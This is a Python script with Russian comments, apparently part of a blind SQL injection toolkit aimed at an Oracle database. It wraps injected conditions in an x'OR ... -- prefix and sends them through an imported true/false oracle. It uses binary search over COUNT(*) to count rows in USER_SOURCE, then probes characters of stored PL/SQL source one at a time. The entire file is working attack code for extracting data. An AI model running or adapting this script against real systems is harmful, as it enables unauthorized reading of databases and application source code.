"""Проверка уникальности строки исходника и работоспособности пробы символа.

Скалярный подзапрос по строке падает ORA-01427, если строк несколько, а
признак «есть хоть одна» не отличает этот случай от «нет ни одной».
Поэтому сначала считаются строки коротким условием, затем делается
контрольная проба символа.

    python3 uniq_probe.py
"""
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from src_read2 import truth, payload_len, LIMIT  # noqa: E402

COUNT_INNER = "(SELECT COUNT(*) FROM USER_SOURCE WHERE LINE=%d AND INSTR(TEXT,'%s')!=0)"
COUNT_PLAIN = "(SELECT COUNT(*) FROM USER_SOURCE WHERE LINE=%d)"


def count_value(inner):
    """Значение счётчика: двоичный поиск по BETWEEN, затем проверка равенства."""
    lo, hi = 0, 64
    while lo < hi:
        mid = (lo + hi) // 2
        cond = '(%s) BETWEEN %d AND %d' % (inner, mid, hi)
        if payload_len(cond) > LIMIT:
            return None
        if truth(cond):
            hi = mid
        else:
            lo = mid + 1
    return lo


def main():
    for line in (136,):
        for token in ('DBMS', 'DBMS_SESSION', 'IDENT'):
            inner = COUNT_INNER % (line, token)
            value = count_value(inner)
            print('строка %d, токен %-14r строк: %s' % (line, token, value), flush=True)
        inner = COUNT_PLAIN % line
        print('строка %d, все объекты: %s' % (line, count_value(inner)), flush=True)

    # контрольная проба символа: 'D' в позиции 42 по короткому токену
    for token in ('DBMS', 'DBMS_SE', 'DBMS_SESSION'):
        inner = ("(SELECT TEXT FROM USER_SOURCE WHERE LINE=136 AND "
                 "INSTR(TEXT,'%s')!=0)" % token)
        cond = 'ASCII(SUBSTR(%s,42))=68' % inner
        ok = payload_len(cond) <= LIMIT
        value = truth(cond) if ok else 'не помещается (%d B)' % len(PREFIX_OK(cond))
        print('проба символа, токен %-14r длина %d -> %s'
              % (token, len(PREFIX_OK(cond)), value), flush=True)


def PREFIX_OK(cond):
    return "x'OR" + cond + "--"


if __name__ == '__main__':
    main()
